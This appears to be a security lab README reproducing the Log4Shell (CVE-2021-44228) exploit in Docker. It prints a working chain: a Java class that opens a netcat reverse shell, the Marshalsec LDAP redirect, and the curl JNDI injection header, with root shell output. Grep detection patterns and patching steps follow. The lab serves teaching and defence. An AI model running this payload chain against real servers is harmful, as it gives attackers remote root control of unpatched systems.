# Log4Shell (CVE-2021-44228) — Research & Exploitation Lab

![CVE](https://img.shields.io/badge/CVE-2021--44228-red)
![CVSS](https://img.shields.io/badge/CVSS-10.0%20Critical-critical)
![Status](https://img.shields.io/badge/Status-Educational%20Lab-blue)
![Platform](https://img.shields.io/badge/Platform-Kali%20Linux-purple)

> A hands-on reproduction of the Log4Shell remote code execution vulnerability in a fully isolated Docker lab environment. This project covers the full attack chain, log-based detection, and remediation guidance.

---

## Overview

**Log4Shell** is a critical zero-day vulnerability in Apache Log4j 2 (versions 2.0-beta9 through 2.14.1) that allows unauthenticated remote code execution via JNDI injection. Disclosed in December 2021, it received the maximum CVSS score of **10.0** and affected millions of systems globally.

This lab reproduces the full exploit chain from scratch — from JNDI injection through reverse shell — and documents real detection artifacts generated during the attack.

---

## Tools Used

| Tool | Purpose |
|---|---|
| Docker | Running the isolated vulnerable application |
| Kali Linux | Attacker machine |
| Marshalsec | Malicious LDAP server for JNDI redirect |
| Netcat | Reverse shell listener |
| Python 3 | HTTP server to deliver malicious payload |
| Java 8 (JDK) | Compiling and running the exploit class |

---

## Lab Architecture

[Attacker — Kali Linux]
|
| 1. Send ${jndi:ldap://172.17.0.1:1389/Exploit} in HTTP header
v
[Vulnerable App — Docker Container]
Spring Boot + Log4j 2.14.1 + Alpine Linux
|
| 2. Log4j fires JNDI lookup
v
[Marshalsec LDAP Server — port 1389]
|
| 3. Redirects to HTTP server
v
[Python HTTP Server — port 8888]
|
| 4. Serves Exploit.class
v
[Docker Container JVM loads class]
|
| 5. Static initializer executes nc reverse shell
v
[Netcat Listener — port 4444]
uid=0(root) — RCE confirmed

---

## Vulnerability Background

### Root Cause

Log4j 2's message lookup feature evaluates `${...}` expressions inside log messages. When user-controlled input containing `${jndi:ldap://attacker.com/x}` reaches a log statement, Log4j fires a live outbound JNDI lookup — with no allowlist, no authentication, and no user consent.

The JNDI lookup reaches the attacker's LDAP server, which responds with a reference to a remote Java class. The JVM fetches and loads that class, and its **static initializer block** runs immediately — giving the attacker arbitrary code execution.

### Affected Versions

| Log4j Version | Status |
|---|---|
| 2.0-beta9 – 2.14.1 | Vulnerable (full RCE) |
| 2.15.0 | Partial fix — CVE-2021-45046 bypass found |
| 2.16.0 | Partial fix — CVE-2021-45105 DoS possible |
| **2.17.1+** | **Fully patched** |
| 1.x | EOL — separate CVEs exist |

---

## Lab Setup

### Prerequisites

```bash
sudo apt update && sudo apt install -y \
  docker.io openjdk-8-jdk maven python3 netcat-traditional git

sudo systemctl start docker
```

### Step 1 — Run the Vulnerable Application

```bash
sudo docker pull ghcr.io/christophetd/log4shell-vulnerable-app
sudo docker run -p 8080:8080 ghcr.io/christophetd/log4shell-vulnerable-app
```

### Step 2 — Set Up Marshalsec

```bash
git clone https://github.com/mbechler/marshalsec.git
cd marshalsec
mvn clean package -DskipTests
```

### Step 3 — Write the Malicious Payload

```bash
mkdir ~/log4shell-lab && cd ~/log4shell-lab
```

```java
// Exploit.java
import javax.naming.Context;
import javax.naming.Name;
import javax.naming.spi.ObjectFactory;
import java.util.Hashtable;

public class Exploit implements ObjectFactory {
    static {
        try {
            Runtime.getRuntime().exec(new String[]{
                "/usr/bin/nc", "172.17.0.1", "4444", "-e", "/bin/sh"
            });
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    public Object getObjectInstance(Object obj, Name name, Context ctx, Hashtable env) {
        return null;
    }
}
```

> **Note:** `172.17.0.1` is the Docker bridge IP. Find yours with `ip addr show docker0`.  
> **Note:** The class must implement `ObjectFactory` — without it the JVM throws a `ClassCastException` and the static block never runs.  
> **Note:** This container runs Alpine Linux, so `/bin/bash` does not exist. `/bin/sh` and `/usr/bin/nc` are used instead.

```bash
javac -source 8 -target 8 Exploit.java
```

---

## Exploit Chain Execution

Run all four components simultaneously in separate terminals:

**T1 — Already running** (Docker container)

**T2 — Python HTTP server**
```bash
cd ~/log4shell-lab
python3 -m http.server 8888
```

**T3 — Marshalsec LDAP server**
```bash
cd ~/marshalsec
java -cp target/marshalsec-0.0.3-SNAPSHOT-all.jar \
  marshalsec.jndi.LDAPRefServer "http://172.17.0.1:8888/#Exploit"
```

**T4 — Netcat listener**
```bash
nc -lvnp 4444
```

**T5 — Fire the exploit**
```bash
curl -H 'X-Api-Version: ${jndi:ldap://172.17.0.1:1389/Exploit}' \
  http://localhost:8080/
```

### Result

connect to [172.17.0.1] from (UNKNOWN) [172.17.0.2] 37859
id
uid=0(root) gid=0(root) groups=0(root)
whoami
root
hostname
0a46ff774536
cat /etc/os-release
NAME="Alpine Linux"
VERSION_ID=3.8.2

---

## Key Technical Findings

### 1. ObjectFactory requirement
This JVM version (1.8.0_181) requires the JNDI-loaded class to implement `javax.naming.spi.ObjectFactory`. Without it, the JVM raises a `ClassCastException` before the static initializer ever runs, silently killing the exploit. This is a real-world compatibility detail that differs between JVM versions.

### 2. Alpine Linux — no bash
The container runs Alpine Linux (BusyBox), which does not include bash. Payloads using `/bin/bash` fail with `error=2, No such file or directory`. The correct binaries are `/bin/sh` and `/usr/bin/nc`. Identifying the OS before writing a payload is essential in real engagements.

### 3. Reverse shell vs bind shell
A reverse shell (`nc -e /bin/sh` calling back to the attacker) was used rather than a bind shell because firewalls typically block inbound connections to servers but allow outbound connections. The victim calling out to the attacker bypasses most inbound firewall rules.

---

## Log-Based Detection

### Saving container logs

```bash
sudo docker logs <container_id> > app.log 2>&1
```

### Detection commands

```bash
# Catches basic JNDI injection attempts
grep -i 'jndi' app.log

# Best detector — catches both plain and obfuscated payloads
grep -iP '\$\{.*:.*\/\/' app.log

# Catches obfuscation variants like ${${lower:j}ndi:ldap://...}
grep -iP '\$\{(lower|upper|::-|env|sys)' app.log

# Clean timeline of all attack attempts
grep 'Received a request' app.log | awk '{print $1, $2, $NF}'
```

### Detection script

```bash
#!/bin/bash
# detect.sh — Log4Shell indicator scanner
LOGFILE=$1
echo "=== Scanning $LOGFILE for Log4Shell indicators ==="

echo "[*] Checking for basic JNDI pattern..."
grep -i 'jndi' "$LOGFILE"

echo "[*] Checking for URI-in-lookup pattern (catches obfuscation)..."
grep -iP '\$\{.*:.*\/\/' "$LOGFILE"

echo "[*] Checking for Log4j substitution characters..."
grep -iP '\$\{(lower|upper|::-|env|sys)' "$LOGFILE"

echo "=== Scan complete ==="
```

### Why the URI pattern is the best detector

A simple `jndi` string match produces false positives from normal Java stack traces. The `${...:...://...}` regex pattern specifically matches the JNDI injection structure and catches obfuscated variants like `${${lower:j}ndi:ldap://...}` that a plain string match would miss.

---

## Patch & Remediation

| Priority | Action | Notes |
|---|---|---|
| 1 (Best) | Upgrade Log4j to 2.17.1+ | Only complete fix; addresses all related CVEs |
| 2 | JVM flag: `-Dlog4j2.formatMsgNoLookups=true` | Partial — Log4j 2.10+ only; bypasses exist |
| 3 | Block outbound LDAP/RMI at perimeter | Defence in depth, not a substitute for patching |

---

## Disclaimer

This lab was conducted entirely in an isolated Docker environment on a local machine. No external systems were targeted. All research is intended for educational and defensive security purposes only. Only test on systems you own or have explicit written permission to test.
